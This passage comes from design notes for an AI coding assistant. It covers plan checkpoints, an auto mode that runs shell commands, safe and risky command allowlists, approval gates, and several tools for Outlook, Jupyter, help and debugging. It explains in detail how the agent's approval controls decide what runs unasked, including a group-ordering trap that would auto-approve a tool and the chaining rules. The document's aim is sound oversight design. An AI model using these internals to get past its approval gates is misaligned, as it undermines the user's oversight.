  A claim from a crashed window is taken over after an hour: a nightly job that stops for ever,
  silently, is worse than an occasional double run. A manual Run is never blocked.

**A scheduled run's report is a file.** `notify`'s `details` used to be an in-memory document,
which dies with the window — and an unattended run is read in the morning, by which time both the
toast and the document are gone. It is written to `reports/`, the toast opens *that*, and the run
log keeps a **Report** button. The guidance tells a run to put findings in `details` and to make
the one-line message say what happened, since that line is all that appears on screen.

---

## 12h. The plan, its checkpoints, and who did what (0.70.0)

A plan the user sets for one chat, held in the **system prompt** so it is as present at step
twenty as at step one. `agent/plan.ts` carries the reasoning for that and for why the reminder is
*not* in `attempt_completion`'s description — a description that changed with the plan would make
the tool block a function of the plan, which is the one thing section 12 rules out.

**The plan is one string, and its steps are derived from it every time.** The obvious design is a
structured list the user edits; it was not taken. The plan is also the prose sent to the model, so
a structured version would be a second representation of one fact — the shape this project has
paid for more than any other. `agent/checkpoints.ts` is the only place a plan becomes steps, and
the panel, the protocol and the prompt all read its output. The numbering is a **contract**:
`plan_progress` takes those numbers and the guidance states them, so a second reading of the plan
anywhere would light up the wrong row.

- **Step ids are content-derived, never positional.** People edit plans mid-task — that is the
  point of being able to. With positional ids, inserting a step at the top silently moves "done"
  onto work nobody did, and the panel then reports it as finished. With content ids, reordering
  keeps every step's progress and *rewording* clears only that step, which is the honest reading:
  a step whose text changed is not obviously the step that was completed.
- **Progress for a step the plan no longer has is dropped**, on the way in as well as out, so the
  panel can never report a deleted step as done.
- **A role chip is ground truth, not a claim.** The assistant declares which step it is on; who
  contributed is recorded host-side from consultations that actually ran while that step was
  active. A coloured row reads as "the reviewer did this", and that is exactly the sort of
  statement nobody thinks to go and check — the same reasoning as `search_codebase` testing the
  filesystem rather than trusting an owner field. A step nobody was consulted on carries no chip.

**`update_plan` lets the assistant propose a plan, and the user approves a diff of it.** Requested
in those terms: the agent may save or modify the plan *after taking permission*. Two rules hold it
in place, and neither is optional:

- **It is in `ALWAYS_ASK_TOOLS`, and its group is `edit` rather than `always`.** That second half
  is the trap: `decideFromPolicy` answers `approve` for the `always` group **before** it consults
  `ALWAYS_ASK_TOOLS`, so grouping it there — tempting, since it edits no file — would have
  silently auto-approved the one permission the feature exists to ask for, with nothing else in
  the suite noticing. `checkpoints.test.ts` asserts the group directly for that reason.
- **It is in `NEVER_AVAILABLE_TO_SCHEDULES`.** A run that can rewrite the plan it is held to is
  bounded by nothing — the same ladder as `schedule_prompt`.

**Both plan tools follow the dispatcher**, so nothing is added to the advertised tool block when
the dispatcher is on. That matters more here than usual: these serve a feature most conversations
never switch on. Hiding them costs nothing because the plan guidance *names them both*, and that
guidance exists only when a plan does. They are registered unconditionally, though — making the
registry a function of whether a plan is set would put the plan into the tool block, which is the
thing section 12 forbids.

**Agent team mode plans before it does anything else** (user-requested, in those words). With no
plan it asks the expert for one, proposes it with `update_plan`, and waits; with a plan it works
it. Which of those two instructions applies is **generated** by `buildTeamGuidance` from a
`hasPlan` flag the bridge passes, not inferred by the model from whether the plan section happens
to be in the prompt — one fixed instruction would tell somebody who already has a plan to go and
make one, which is how a standing instruction stops being read at all. The same split that keeps
the roster generated and the advice editable. A question the assistant can simply answer is still
answered rather than planned.

### A specialist has to know who else exists (0.71.0)

Reported from real use: a plan came back naming specialists that were never set up. The expert is
the role most often asked for a plan, it had no idea who the team was, and so it wrote the team it
would have liked. The assistant then either spent a round trip being refused by `ask_agent` or
quietly skipped that step — and either way the user had approved a plan containing work that was
never going to happen.

- **Every consultation carries the roster**, including the roles that are *not* available and why.
  Listing only who is available reads as a suggestion, and a model with a strong prior about how
  software gets reviewed reaches for a reviewer regardless. Naming who is missing, and saying that
  proposing work for them is wrong, is what turns a list into an instruction. It costs a handful
  of tokens.
- **`buildTeamGuidance` takes the whole team and filters inside it.** It used to be handed a
  pre-filtered list, which made "who is available" a decision taken in two places for two
  audiences — the assistant's roster and the specialists' briefing — and only one of them could
  know about the roles that are absent. One input, one filter, both lists out of the same
  `resolveTeam` result, so they cannot disagree about who exists.
- **Assigned-but-unreachable is not the same as unassigned**, and the wording distinguishes them.
  A role whose profile has since been deleted is reported as unavailable *with that reason*; calling
  it "not set up" would send the user to configure something they had already configured.
- **It holds whichever model is the expert, by construction.** `consultAgent` assembles the prompt,
  briefing included, **above** the `agent.kind` branch, so the Claude CLI and a provider profile
  are handed identical text. `briefing.test.ts` pins that ordering by reading the source, because
  the failure is invisible: switching expert would quietly produce worse plans with nothing to
  point at.
- The old `team.test.ts` assertion was `not.toContain('**tester**')` — it encoded the weaker rule
  that an unassigned role is simply absent, which is the rule that allowed this. It was updated
  rather than worked around; what must still never happen is an unavailable role being offered as
  consultable, and that is what the replacement asserts.

---

## 12i. Auto mode, and the checkpoint that had to move (0.97.0)

Requested as *"auto mode like yours"* — the way this assistant works when it reads with `cat`,
searches with `grep`, and makes a mechanical change with `sed` or a heredoc, reaching for the
dedicated file tools only where the shell cannot do the job. It is a **mode** (§8), because it is
entirely guidance: the tool groups are Code's exactly, nothing is withheld, and §12's cache rule
is satisfied because a mode is resolved once per turn.

- **It moved the checkpoint, and that is the load-bearing part.** The loop snapshots before the
  first tool in the `edit` group, which is where edits come from in every other mode. Auto mode
  puts them in the shell, so without `Mode.commandsEdit` the first `sed -i` would run with no
  rollback point and **the Rollback button would still be there**, covering nothing. A control
  that is present and inert is worse than one that is absent. Scoped to the mode that asked for
  it: a `git status` in Code mode taking a snapshot is a change nobody requested.
- **What it trades is the diff, and the guidance says so rather than the release notes.**
  `apply_diff` renders what changes and the user approves *that*; `sed -i 's/a/b/'` is ground
  truth about the command and silent about the file. Invariant 8 holds either way — the literal
  command is shown and it is what runs — but reading a command is not as easy as reading a change.
  So the guidance sends mechanical work to the shell and keeps content edits on `apply_diff`,
  which is also where each is better.
- **`cat` is not `read_file`.** §6's read-before-edit set is populated by `read_file` alone, on
  purpose. The guidance says so, because the alternative is learning it from a refused edit.
- **Nothing widens the approval gate.** Twelve small commands ask twelve times, which is why the
  guidance says to work in fewer, larger ones. This mode pairs with the exact-match command
  allowlist (§8); it does not replace it.

---

## 12j. Five reported faults, and where each one actually was (0.105.0)

Reported together. Two of them were features that looked present and had no other end, which is
the shape §19 keeps recording; one was a pattern nobody had thought of as code.

- **The `@` picker was blind to case, and it is the picker's own glob that was wrong** (reported:
  "still not finding many files in my local code base... any cache has to be cleared?"). No cache.
  `vscode.workspace.findFiles` is ripgrep underneath and ripgrep globs match case exactly —
  measured against the shipped `rg.exe`: `**/*app*` returns **nothing** for `App.tsx`, `**/*App*`
  returns it. So lowercase typing never found a PascalCase filename, which in a TypeScript or
  Python repository is most of them. **Every other part of the feature had already decided this
  the other way** — `compareMentionCandidates` and `matchesMentionQuery` lowercase both sides, and
  the Node host's walk does `toLowerCase().includes()`. One place disagreed, which is why it read
  as the *search* being broken rather than the pattern.
  The second half: the typed text went into a glob parser unescaped, so `@data[1].csv` was a
  character class and matched nothing — the picker went empty exactly when somebody was being most
  specific.
  **`context/mentionGlob.ts` owns the compilation, and the segment now crosses the host boundary
  as text rather than as a pattern.** The Node host used to be handed a glob and strip the `*`s
  back out to recover the text; that worked only while the pattern was a bare interpolation, and
  `[aA][pP][pP]` would have become its needle. One fact, expressed once by whoever needs it.
- **Python tools could not be published to a bucket, and the missing part was a checkbox.**
  `onToolSaved` had uploaded a newly created tool to whichever mirror carries `publish` since
  0.99.0, and `python/sharedWiring.test.ts` asserts it does. `S3Section` rendered that checkbox
  under `kind === 'skills'`, so no *tools* folder could ever carry the flag and the host's
  condition was unreachable. Downloading worked, which is what made it look like syncing worked:
  files arrived, nothing went back, and nothing on screen suggested a direction had been left out.
  `S3Section.test.tsx` is a render test for the same reason `ComposerAttach.test.tsx` is one — the
  defect was a single rendering condition, invisible to every test of the behaviour it prevented.
- **Auto mode's own rules had nowhere to be edited** (asked as "how to add own rules for auto
  mode?"). `commands.risky` and `commands.safe` have been in the schema and in
  `decideFromPolicy` since they were added, and the honest answer was "hand-edit `config.json`",
  which nobody was told either. `settings/CommandRules.tsx` now edits both, under Approvals.
  **The two lists are worded differently on purpose and must stay that way:** a wrong risky rule
  fails closed (an extra prompt), a wrong safe rule fails open (something runs unseen). That
  asymmetry is why one matches a substring anywhere and the other a prefix, and why the safe half
  spends its words on what it gives away.
- **And the mode was not the one anybody thought.** The reported symptom was Auto mode asking
  about `git status`, which `safeCommands.ts` has covered since 0.103.0. Reading the running
  config settled it in one line: `modeId` was `junior`, which `RENAMED` maps to `agent-team`, and
  that mode has no `autoApproveSafeCommands`. Nothing was broken. **Check which mode is actually
  selected before reading the approval path** — and note the general habit held again: the file
  said in one line what three rounds of source inspection had not.

- **The safe list was Unix-named, and `execute_command` runs through cmd.exe** (0.106.0, reported:
  Auto mode "still asks for a lot of read-only commands"). `NodeTerminal` spawns with
  `shell: true`, which on Windows is `%ComSpec%` - so the shell in front of every command is cmd,
  and `type` and `findstr`, the two commonest read-only operations there, were **not on the list at
  all**. Nor was anything else cmd provides.
  **This is 0.104.0's fault one level up.** That one covered `python` and missed `py`,
  `python.exe` and an interpreter reached by path; this one covered `cat` and `grep` and missed
  the shell they would have to run in. The list went from 40 entries to 131: cmd natives, the
  read-only git subcommands an agent actually reaches for, version flags, and the checkers that
  cannot rewrite what they check.
  **The two questions still decide every entry**, and the near-misses are worth keeping written
  down: `eslint` and `ruff check` take `--fix`, so the program can write through its own flags;
  `black` writes unless `--check` is given, so only that phrase is vouched for; `pytest` runs what
  it collects; and `git tag` **lists** with no argument and **creates a ref** with one, which a
  prefix cannot tell apart, so it is absent rather than guessed at.
  **`date` is on it only as `date /t`**, because a bare `date` in cmd *prompts* and waits on
  stdin - auto-approving something that hangs means the tool sits until its timeout and reports
  it as the command being slow.
- **And the panel now says whether the list is in force.** The reported symptom was Auto mode
  ignoring its own rules; the stored `modeId` was `junior`, which resolves to Agent team, which
  has no relaxation at all. Nothing was broken and nothing said so. **A panel that describes a
  rule without saying whether it applies is one you can read twice and still be wrong about.**
- **The built-in lists are rendered, not summarised.** Both come from core's own constants through
  `browser.ts`, so the panel and the approval path cannot disagree about what is covered - and the
  question that brings anybody to this panel is "why did it ask about X?", which three examples in
  a sentence cannot answer.

## 12k. `outlook_create_draft` (0.105.0)

Compose a message in the running Outlook — recipients, cc, bcc, subject, body, attachments, and
images embedded in the body — and put it on screen. Requested in exactly those terms: fill it in,
show it, and let the user press Send.

- **There is no send, not behind a flag** (in a chat; a schedule may send to approved addresses since 2026-12-31, §12ci). A `send` parameter is one wrong argument away from a
  half-written message reaching a distribution list, and the model generating that argument is the
  one that wrote the body. `outlookDraft.test.ts` asserts `.Send(` appears nowhere in the worker,
  the way `office.test.ts` pins the absence of `Invoke-Expression`.
- **Displayed, never saved.** Closing the window is what offers to file it, so deciding against
  sending leaves nothing behind — the same escape hatch the Excel tools keep by leaving a workbook
  dirty. `Display($false)`, because a modal call would hold the single request pipe.
- **In `ALWAYS_ASK_TOOLS`**, and the preview names every recipient and every file rather than
  counting them (invariant 8): "send to 12 people" hides which twelve, and the recipient list is
  the part of a draft that does the damage when it is wrong.
- **Attachments are added before the body is written**, and that ordering is load-bearing: an
  inline image is an attachment carrying a content id the HTML refers to, so setting `HTMLBody`
  first leaves Outlook holding img tags that resolve to nothing — which renders as the picture
  having failed to attach rather than as the order being wrong.
- **Recipients are resolved, not just assigned.** Assigning a string to `.To` leaves an unknown
  name sitting there looking correct and failing at send time, in front of whoever is sending.
  Unresolved ones are named back and **left in place** — they may be external addresses the
  address book has no entry for, and silently dropping a recipient is the worst available failure.
- **Not in `NEVER_AVAILABLE_TO_SCHEDULES`**, deliberately. Everything on that list authorises a
  capability or changes state nobody will review; this does neither, because the review *is* the
  feature. Closer to `open_email` than to `excel_write_range`.
- Paths go through `resolveToolPath`, so the deny list, confinement and the out-of-workspace
  prompt apply exactly as they do to `read_file`.
- **Not verified against live Outlook.** The worker half is pinned by reading `worker.ps1` and the
  tool half by a fake bridge; a draft has never been composed against a real mailbox.

## 12l. Python tools inside a live Jupyter kernel (0.105.0)

Asked for a notebook that drives the Node host and wants tools to see the session's own state —
the dataframe already loaded, the model already fitted. `python.jupyterConnectionFile`, or
`light-code --jupyter-kernel <connection file>`, and tool calls execute **in that kernel**.

- **The notebook names its kernel; nothing here guesses, and that was the question asked.** A
  kernel knows its own connection file (`ipykernel.get_connection_file()`) and nothing outside it
  does. From another process all you can do is list `<runtime-dir>/kernel-*.json` and pick, and
  with two kernels running — ordinary for anybody using Jupyter — a guess means running a tool
  inside the wrong notebook. **Newest-by-mtime is right most of the time and silently wrong the
  rest**, which is the worst shape a default can have. Same refusal §12c makes about attaching to
  an Excel session. `discoverKernels` therefore *offers*; `describeKernels` says plainly when it
  cannot tell two apart, and calls a single candidate a candidate, because a connection file
  outlives a kernel that was killed.
- **The session variable beats the stored one.** A session launched by a notebook was told by the
  only thing that knows; a stored path is stale the moment that kernel restarts, because Jupyter
  writes a new file. Specific and current beats general and possibly old.
- **The kernel is part of the worker's environment fingerprint**, so pointing at a different
  notebook restarts the worker. A child takes its environment once, and without this the tools
  would keep working — in the wrong place, silently. Set inside `PythonManager.childEnv()`, which
  §13 requires to be the only owner.
- **The registry is untouched by this.** A tool still had to be approved here, with its source
  shown, before it could be called at all — so this widens *where* code runs, never *who* may run
  it.
- **Verified against a real kernel end to end, and that is how two defects were found**, neither
  visible by reading:
  - **`_kernel_preamble` was defined and never called.** Every tool call reached a kernel that had
    never heard of `_lc_json` and died with a `NameError` on line 1 of the cell — which reads as
    the *tool* being broken. Nothing in the config, the schema or the wiring was wrong. The same
    shape as `s3.tools` shipping with nothing on the other end.
  - **`import light_code` failed in the kernel.** The worker registers that helper in its own
    `sys.modules`, which the kernel has never heard of, so moving a tool into a kernel turned a
    working tool into an ImportError pointing at the tool. It is installed in the kernel now, with
    `session` bound to the notebook's namespace and `call_tool` **raising with a reason** — the
    callback rides on the worker's stdio and the kernel has no route back to the host, so an
    honest refusal beats a name that exists and hangs.
- **The result comes back behind a marker**, never read off the output: a kernel is full of
  libraries that print banners and deprecations on the same channel as the answer. §14 records
  this going wrong in the identity and credential wrappers.
- A value that will not serialise comes back as its `repr`, **said out loud** (`resultIsRepr`), so
  nobody reads a picture of a DataFrame as the structure.

## 12m. Light Code's own documentation, as a tool (0.107.0)

Asked for directly: *"possible to provide built knowledge about light code to light code itself,
so that it can answer me on how to use certain features or how to make certain config changes?"*
`help/topics.ts` is the handbook and `tools/help.ts` the tool - `light_code_help`.

- **A bundled corpus, not retrieval.** `search_docs` is the obvious home and the wrong one: it
  needs an embedder and a vector store, both off by default. **A help system that only works once
  you have configured search is absent exactly when somebody is stuck configuring things.** This
  is plain text in the bundle, matched lexically, working on a fresh install with nothing set up.
- **A tool, not prompt text.** The handbook is far too large for the prompt, and section 12's
  cache rule means it could not be swapped in per turn anyway. As a tool it arrives as a *result*,
  mid-conversation, where it costs nothing at the prefix - the carve-out section 12 already makes.
- **Advertised even when the dispatcher hides everything else.** "How do I turn Excel on?" does
  not look like a request to go and search for a tool, so a model that has to *think of searching*
  answers from what it half-remembers about products with similar names instead. One stable entry
  at the front of the prompt is the price, and a stable entry is what the cache rule asks for.
- **`topics.test.ts` reads every config key the handbook names and fails if the schema lacks it.**
  A document that describes a product it has drifted from is worse than none - section 14 records
  that happening to `docs/hosting.md` - and this one is worse placed still, because the assistant
  repeats it to the user as fact. Modes and settings tabs are checked the same way. Prose cannot
  be, which is why entries are about mechanisms rather than about where buttons sit.

**Four ranking faults, every one found by driving it with ordinary questions rather than by
reading it.** They are pinned as a set in `topics.test.ts` because each is a different lesson:

- **A long catch-all topic wins on volume.** `troubleshooting` mentions every feature in passing,
  so "run something every morning" landed there rather than on `schedules`. The body's
  contribution is capped: a body hit means the topic *touches* the subject, a title or keyword hit
  means it *is* the subject, and only the second should decide.
- **Filler in a title scores as the subject.** "how do I teach it about our internal library" went
  to Approvals, whose title was "stopping it asking **about** everything".
- **A generic verb in a title magnetises the commonest shape of question.** "change" sat in
  Checkpoints' title and caught "how do I change the colour"; "writes" sat in the Python tools
  title and caught "can it write an email for me". Both retitled. **In a help system, "how do I
  change X" is most of the questions** - so a title must name its subject and nothing else.
- **A compound keyword must not contribute its separate words.** `config file` gave the overview
  topic "file", which then scored as strongly on "it is not finding my files" as the topic
  actually about that. Splitting a compound does not add specificity, it spends it. A matched
  phrase now outranks any single word, because it is strictly more specific.

**And it says when it has nothing.** Below the body cap no topic is *about* the question, so
returning the top of a pile of noise would be a coin toss presented as an answer - "nothing
happens when I send a message" came back as the Outlook topic, which would have had the model
explaining mail to somebody with a broken session.

## 12n. Auto mode on Windows, which is the platform it is used on (0.108.0)

Asked for directly: *"windows is my main operating system in office, please make sure auto mode
works 100% as advertised in windows"*. Three faults, all Windows-only, all found by **running the
shell** rather than by reading the code.

- **The guidance named the wrong shell.** It said *"On Windows that is PowerShell unless it has
  been configured otherwise"*. It is **cmd.exe**: `NodeTerminal` spawns with `shell: true`, which
  is `%ComSpec%`, and nothing had ever configured it otherwise **because there was no setting to
  do so**. Measured: `Get-ChildItem` in that shell returns exit 1 and *"is not recognized as an
  internal or external command"*. So on this product's primary platform, the mode's own
  instructions produced commands that could not run - and the model would keep producing them,
  because the prompt said to.
- **Its advice about cost was backwards.** It told the model to work in *fewer, larger, chained*
  commands, because each is approved separately. True in Code mode; **wrong in Auto**, where the
  safe list refuses anything containing `&` and so a chained command can never be auto-approved.
  Following it converted several free commands into one prompt. The mode built to remove
  interruptions was instructing the model to create them.
- **It named tools without checking they exist.** A developer machine with Git for Windows has
  `grep`, `sed` and `head` and they work in cmd; a locked-down corporate build has none, and
  guidance naming them yields a run of "not recognized" errors that reads as the assistant being
  broken rather than as the prompt being wrong about the machine.

**The fix is not a better hard-coded sentence.** `modes/autoGuidance.ts` *generates* the guidance
from `platform/node/shell.ts`, which resolves the real shell and probes PATH - the move
`buildTeamGuidance` already made, for the same reason: a prompt that **states** the environment is
a second copy of a fact the host already knows, and it drifts the moment either changes. `AUTO_MODE`
now carries no `guidance` string at all, and a test asserts that.

**`commands.shell` is the setting §16 always specified and nothing implemented** ("pwsh if
present, else cmd, configurable" - only the last word was true). **The default is deliberately
unchanged.** Switching to PowerShell would silently break `ls -la`, `head -5`, `sort file`,
`diff a b` and `where x`: every one is a cmdlet alias there and fails on those arguments. Verified
both ways by running them - default gives cmd.exe and refuses `Get-ChildItem`; `powershell.exe`
gives 5.1 and runs it.

**`autoGuidance.test.ts` asserts every idiom the guidance recommends is auto-approved**, across
four environments. That is the whole of what "works as advertised" means here, and it is the only
check that could catch the promise breaking *silently*: the mode tells the user reading will not
interrupt them, and an example in its own prompt that is not on the safe list means the model obeys
and the user gets exactly the prompts the mode exists to remove, with nothing anywhere to say why.

**Two smaller things, both measured.** A Windows `%ComSpec%` is an absolute path, so the shell is
named by basename - putting `C:\WINDOWS\system32\cmd.exe` in a prompt is noise that also invites
invocation by path. And the "invoke by bare name" example list is drawn from tools that are
*present*: the first draft named `rg` on a machine without it, which is this section's own fault
reintroduced in a footnote.

**The setting reached the UI one release later** (0.109.0), which from the outside is the same as
not having it - the gap `always: true` and the per-project override each shipped with. Settings ->
Approvals -> "Shell commands run in". It **states the shell that is actually running**, not just
the stored value: that value is normally empty, because the default is the platform's, and "empty"
says nothing about what commands are going through - which is the whole fault this section is
about, in miniature. The resolved shell and the PATH probe are computed host-side and reported,
because a webview has no `%ComSpec%` and no PATH, so a panel deciding for itself would be guessing
exactly as the prompt was. Choosing PowerShell warns **before** the switch rather than after a
command stops working.

**Still true and worth not forgetting:** a program reached by a path under `Program Files (x86)`
contains brackets, which `couldChain` refuses, so it prompts. The metacharacter rule is not
weakened for it - that rule is absolute on purpose and has no grammar to get wrong. The guidance
tells the model to use bare names instead, which resolve through PATH.

## 12o. The approval panel that would not go away (0.110.0)

Reported: *"when I click approve, I see the notification that 1 tool approved, but that approval
window is not leaving... sometimes it seems to be showing some tools for reapproval."*

**Two folders holding the same tool name, which 0.99.0 deliberately supports** - that is how a
bucket mirror sits beside the folder you write to. Each folder keeps its own `.registry.json`,
which is exactly what makes approvals per-machine. So the second copy had no entry and was
reported `unapproved`, while the Approve button records against the **first** folder holding the
file - the one already approved. Measured with a real filesystem before the fix: two pending, then
**one** pending after approving, and the button can never clear that one. The panel came back
identical for ever, and the toast said a tool had been approved, which was true.

**The fault was one of category, not of bookkeeping.** `unapproved` and `hash-mismatch` mean *this
cannot run until you read it*, and that is false the moment another folder has claimed the name:
the tool runs, from approved code. What is true of the extra copy is that it is **shadowed**, which
`loadRegistries` already had a word for and was already emitting for the case where both copies
load. It simply never applied it to the copy that failed to load.

**The security property is untouched, and that is worth being explicit about.** Nothing here loads
anything. A reclassified issue belongs to a file that was not loaded and will not be; the file that
*is* loaded got there by matching an approved hash. What changed is only what the user is asked
about. `registryShadowing.test.ts` pins both halves - including that a name nothing else claimed is
still asked about, and that a change to the *winning* file is still refused.

**A second, Windows-only fault in the same function.** `path.resolve` preserves case, so
`d:\proj\.lightcode	ools` and `D:\proj\...` are one folder spelled two ways and both survived
an exact-string filter: the folder was read twice and every tool in it listed twice. §16's rule
about case-insensitive path comparison, in a function that had never applied it - the same trap
`approvals` hit when it keyed a workspace path in JSON. And because the panel sends one name per
row, a duplicate made `handleApprovePythonTools` report "2 tool(s) approved" for one tool.

**"I am guessing last approval in the list only getting stuck" pointed at a *second* cause**, and
it is the one worth remembering. A tool that **parses but fails to load** - a missing dependency,
an import that raises - is reported `unapproved` and can never be approved, because pinning it
would have the registry certifying broken code (§13). That is correct behaviour and it was
completely invisible: the row looked like every other one, the reason went into a toast that said
"1 tool(s) approved" first and scrolled past, and the only move left was to press Approve again
and watch nothing happen. **A dead end that looks like a button is worse than an error.** The
reason is now reported per tool and shown in the row, with what will actually help.

**And the rows were keyed by name.** Two folders can legitimately hold one name, so two rows
shared a React key - a list React cannot update predictably as it shrinks, which is the other
half of "the last one sticks". Keyed by path now.

**`sharedWiring.test.ts` was reading a different function than it named.** It sliced from
`'async function handleApprovePythonTool'`, which is a **prefix of** `handleApprovePythonTools`, so
it matched the plural one first and passed only because a third function happened to fall inside
its 1800-byte window. Adding a comment broke it - the right outcome from the wrong cause. It now
anchors on full signatures and slices to the function's own closing brace, and checks **both**
approval paths.

## 12p. Reading a `.msg`, and moving folders (0.112.0)

Two asks: *"is it possible to sync tools and skills from previously used folder to newly using
folder or bucket?"* and *"light couldnt read the outlook msg file, do we have tool for it?"*

### `.msg` (`documents/cfbf.ts`, `documents/msg.ts`)

**It failed in the worst available way.** A `.msg` is a compound file, and `extractDocument` had
no case for it - so it fell through to `buffer.toString('utf8')` and came back as mojibake with
fragments of the real subject in it. `pdf.ts` already refuses to return glyph soup for exactly
this reason: a model handed fragments summarises them confidently. Measured side by side, which is
the clearest justification this feature has.

- **Hand-written, like the PDF reader and for the same reason**: a library is megabytes every user
  downloads whether or not they open one. What is needed is narrow - read named streams out of a
  directory - rather than the whole of MS-CFB.
- **The mini stream is the part readers get wrong.** A subject is far under the 4096-byte cutoff,
  so it lives in the mini stream chained by the mini FAT. A reader that only understood ordinary
  sectors would return nothing for the one field everybody wants and look like it had worked.
- **The directory is walked, not searched.** It is a red-black tree per storage, and walking needs
  no understanding of the colouring or ordering - both of which real files get wrong often enough
  that libraries carry workarounds.
- **The HTML body is a fallback, never a pass-through.** `office/mailFormat.ts` records why: an
  Outlook body is thousands of tokens of `mso-` markup around a few lines of text. The plain-text
  body wins, and when it is missing the reader is **told** the text came from HTML - because in
  work email the formatting is often the message.
- **The fixture is validated by somebody else.** `scratchpad` writes it and reads it back with
  `olefile`, a third-party implementation, which confirms the signature, directory and stream
  contents. A fixture produced by the code under test agrees with that code whatever either does.
  **Not verified against a message saved by real Outlook** - that is the first thing to check.

### Moving folders (`migrate/folders.ts`)

Changing `skills.dir` or `python.toolsDir` left everything behind, and turning a bucket on
published only what was written *next* - `onSaved` fires on a write, so an existing folder stayed
invisible to the team for ever.

- **A copy, never a move, and never an overwrite.** The old folder is untouched, so a migration to
  the wrong place costs nothing to undo; a name already at the destination is **skipped and
  named**. Replacing would mean somebody's newer version being silently overwritten by the older
  one they were migrating away from - the worst outcome for an operation whose point is not losing
  anything. `errorOnExist` is the second lock, because a sync can bring a name down between
  planning and running.
- **A copied Python tool arrives unapproved**, and dotfiles are skipped so `.registry.json` never
  travels. Approval is per folder because that is what makes it per machine (§13); a tool must not
  become runnable because a file was copied next to it.
- **The confirmation is the preview.** The host must read the folder to know what is in it and has
  to confirm anyway, so a second list rendered in the panel would be one fact computed from two
  reads of a folder that can change between them. It **names** what it will copy rather than
  counting it.
- **The path stays typeable** (§19): a browser has no picker, so a Browse-only field would make
  the feature absent on the Node host - and an old folder is often on a share anyway.
- **The folder is resolved from config, not from the runtime** (0.113.0, reported: "upload all
  existing python tools gives no local folder to copy from"). Both handlers asked
  `python.toolDirectories()`, and `PythonManager.configure` sets its `toolsDir` only *after*
  returning early when dynamic tools are off - so with the feature switched off the list was empty
  and the answer was "there is nowhere". **The deeper mistake was asking the wrong thing:** copying
  `.py` files in, or uploading them to a bucket, does not need the Python runtime at all. The
  folder is a fact about configuration and the files are on disk either way.
  `defaultPythonToolsDir` in `python/registry.ts` owns that default now, so the manager and the
  bridge cannot disagree, and `toolsFolder.test.ts` pins both halves - including that the manager
  really does report nothing when the feature is off, so the reason the bridge stopped asking it
  stays visible.

## 12q. Reading a live debug session (0.116.0)

Asked for as "read from terminal and the current debug session, for investigation, ideally for
more than Python." Two different asks that turned out to have very different answers.

- **Terminal reading was dropped, not built.** VS Code gives an extension no "read what is
  currently on screen in this terminal" API — only ways to send text to one, or to capture output
  from a command the extension itself started with shell integration. Neither covers "read a
  terminal the user is typing into by hand," so building a version that only sort-of worked would
  have been worse than not offering it. Said plainly rather than shipped as a half feature.
- **A debug session is a genuinely different case, and the reason is the whole justification for
  building this at all: every debugger VS Code hosts — Python, Node, Go, C++, whatever is
  installed — speaks the same Debug Adapter Protocol underneath.** `read_debug_session` is built
  against DAP requests (`stackTrace`, `scopes`, `variables`) rather than anything
  language-specific, so "if possible for other languages too" is answered by the mechanism itself
  rather than by adding per-language cases. `session.type` (`python`, `node`, `go`, …) is read and
  reported, never branched on — a test asserts the renderer produces correct output for a
  `node`-typed and a `go`-typed session with no Python involved at all.
- **A tool, not an `@` mention** — the other fork this was asked about. "Investigation" is the
  model noticing it needs debug state (a crash, an exception, unexpected behaviour) and reaching
  for it, not the user remembering to type `@debug` every time. `read_debug_session` is `read`
  group, ordinarily advertised like the Excel/Outlook tools, gated only on whether the host can
  offer it at all.
- **Output has to be watched forward, not asked for after the fact.** A debug adapter has no "give
  me the last 50 lines" request — `output` events only ever arrive pushed forward as they happen.
  `apps/vscode/src/platform/debugSession.ts` registers one wildcard tracker
  (`registerDebugAdapterTrackerFactory('*', …)`) at first bridge construction and keeps a bounded
  per-session buffer, so the tool answers instantly from what has already arrived rather than
  querying the adapter for something it cannot answer.
- **No cross-session lookup, and no `sessionId` parameter.** The tool always answers for
  `vscode.debug.activeDebugSession` — "whichever one you are looking at" is the only session a
  chat running alongside it can mean without asking.
- **Read-only by construction**, the same restriction §12b puts on the Claude CLI expert and for
  the same shape of reason: this is in the `read` group, can inspect a call stack and its
  variables, and cannot step, continue, or set a breakpoint. A tool that could also drive the
  program the user is looking at is a different, larger decision than the one this was asked for.
- **No privacy toggle, deliberately, and the reasoning is the comparison worth keeping.** A paused
  program's variables can hold a secret — an API key sitting in a local variable mid-request. But
  unlike Office or mail, this is not a standing background capability watching something of the
  user's; it only ever answers for a debugger the user personally started, in this window, right
  now, and it goes through the same `read`-group approval every tool that can see secrets already
  does — `read_file` carries the identical risk and has no special toggle either. Adding one here
  would be protecting against a risk `read_file` already carries and nobody asked to gate.
- **Absent rather than present-and-failing, the rule every other host-specific tool here
  follows.** `HostServices.readDebugSession` is optional; the Node host and the browser UI have no
  `vscode.debug` API and simply do not supply it, so the tool is not registered there at all —
  same shape as `offersOffice`.

**Not verified against a real Extension Host or a live debugger of any language.** The rendering
and the tool's own logic are covered by `tools/debugSession.test.ts`; the DAP wiring in
`apps/vscode/src/platform/debugSession.ts` — the tracker, the buffer, the `stackTrace`/`scopes`/
`variables` sequence — has only been read, not run against a real paused program. That is the
first thing to check.

## 12r. Team sharing that actually reaches people (0.117.0)

Reported as "search team skills is dead, other people couldn't see the team skills", with "will
newly created tool docs be sent to the team?" and "make sure sharing stays solid". Four defects,
each able to produce that symptom alone, and none visible from the chat.

- **Alias names were stored exactly as typed, and OpenSearch only accepts lowercase.** A capital or
  a space made the name unusable on the machine that typed it (the attach and the search both
  refuse it), and a colleague who typed the same name in lowercase was using a *different* name.
  `merge` in `rag/aliases.ts` now lowercases on the way in and out — so configs already saved with
  capitals work unedited — and `aliasProblem` refuses unusable names at save, in the panel and
  host-side. Same fix covers `embedder.indexAlias` (team codebase search).
- **Nothing said *why* team search was absent.** The tool was registered inline on four
  conditions and nothing could report which was missing. `resolveTeamSkills` is now the one
  owner, read by the registration, the prompt's `teamSkillsAvailable` and the new **Test team
  search** probe (Settings → Skills → Team skills). The probe runs the real tool and reports, per
  alias, whose skills came back — a list containing only "you" is "colleagues can't see mine"
  read from the other side. It also enforces §12e's OpenSearch-only rule, which nothing did.
- **The status check was presence-only**, so a skill edited after sending stayed green while
  colleagues read the old text — and 0.115.0's changelog claimed the opposite. It now scans the
  collection and compares the stored text with `teamSkillText(skill, body)` from the file:
  indexed / changed since sent / not sent.
- **An enabled bucket folder was never read on its own.** New skills and tools were uploaded the
  moment they were written and then reached nobody until each colleague pressed Sync — while the
  schema's own comment on `enabled` said a folder is read "on every panel open". `startMirrorSync`
